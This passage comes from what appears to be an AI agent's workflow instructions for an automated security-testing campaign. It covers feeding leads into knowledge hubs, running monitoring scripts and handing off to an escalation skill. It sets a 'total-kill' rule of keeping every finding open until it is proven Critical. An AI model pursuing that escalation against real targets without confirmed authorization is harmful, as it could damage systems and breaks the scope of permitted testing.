2. **AIYZEN-HUB (auto: full VAULT-TREE feed, ALL backends)** - before yielding run `aiyzen-hub feed <t>` (fallback `python3 "${AIYZEN_ROOT:-$( [ -d $HOME/arsenal-skills/scripts ] && echo $HOME/arsenal-skills || echo $HOME/.aiyzen )}"/scripts/hub_all.py --target <t>`). It aggregates this skill's output into `state/leads.jsonl` + [[Targets/<target>/Leads Hub]] and mirrors the FULL vault TREE (dirs + every note) to EVERY hub: PRIMARY = Obsidian vault + SilverBullet desktop (space = same vault, zero-copy) + SilverBullet web mirror; MIRRORS = SiYuan doc tree, Trilium tree; plus Neo4j ingest+paths, hub app, HackMap - so each one can build its own nodes and interconnect. The feed is IDEMPOTENT: it reuses the existing notebook/parent/note set and rebuilds children, never appends duplicates. Every 5 test rounds the loop re-runs it. No lead stays only in chat.
**MANDATORY on every run (any session, after any restart):** DISK-FIRST - write `state/tests/<skill>/report.md` + `report.json` + `raw/` BEFORE feeding; every download goes to disk. LOOP - in a category loop call `category_loop.py next/advance`; a silent/failed subagent = round zero (rerun on another free model). MONITOR - after each landing run `loop_monitor.py --target <t>` (exit 1 = anomaly + hint) and `lead_categorizer.py --target <t>` for new leads. DIRECTION - persist every verdict/gate/next lever with `direction_note.py --target <t> "<note>"` (vault Direction.md) and link leads via `--lead <id>`. ESCALATE - total-kill standard: keep every finding open until Critical/P1; Medium/Low are unfinished. A close needs two different-premise loops + a named gate; quality over quantity (one proven Critical over ten Mediums); set `total_kill: true` in findings.jsonl only when proven; log every attempt with `escalation_log.py` (premise/test/result/gate) or it did not happen. TOP - read `Brain/TOP.md` (or `hub_store.py --top`) first: ranked findings, escalation gaps, chains, coverage; ADVISOR - operator-invoked only: run `aiyzen advisor --project <task dir>` when the operator asks, then consume its .json actionable_leads; never auto-launch or daemonize it. SUBQ COUNCIL - the hourly subq-council tick (Savant 1.4 full-snapshot survey + Snap 1.3 top-10 decision) reads this handoff's hub/brain/state; on the operator's `subq tick` or the hourly automation run `scripts/subq_sync.py --project <dir>` (no-op when the snapshot hash is unchanged, `--now` forces). BRAIN - run `hub_feeder.py --target <t> --ensure` (starts the background DB feeder) then `--once` to sync now; the per-project DB lives inside the vault (`<vault>/Brain/hub.kuzu` + `hub.duckdb`) and auto-derives findings, escalation gaps, blast radius, chain candidates, coverage gaps and what-did-i-miss notes.
3. **Next owner** - `escalation-on-landing` has FULL read access to the whole campaign directory (`state/`, `urls/`, `mine/`, `recon/`, `findings/`, `audit/`, evidence) AND the AIYZEN-HUB state (`state/leads.jsonl`, `state/lead_graph.json`, `state/neo4j_paths.json`, [[Targets/<target>/Leads Hub]]) before it starts - never a slice. Fallback owner is `campaign-autopilot` if the primary cannot run; route on the typed row (`next_skill`).
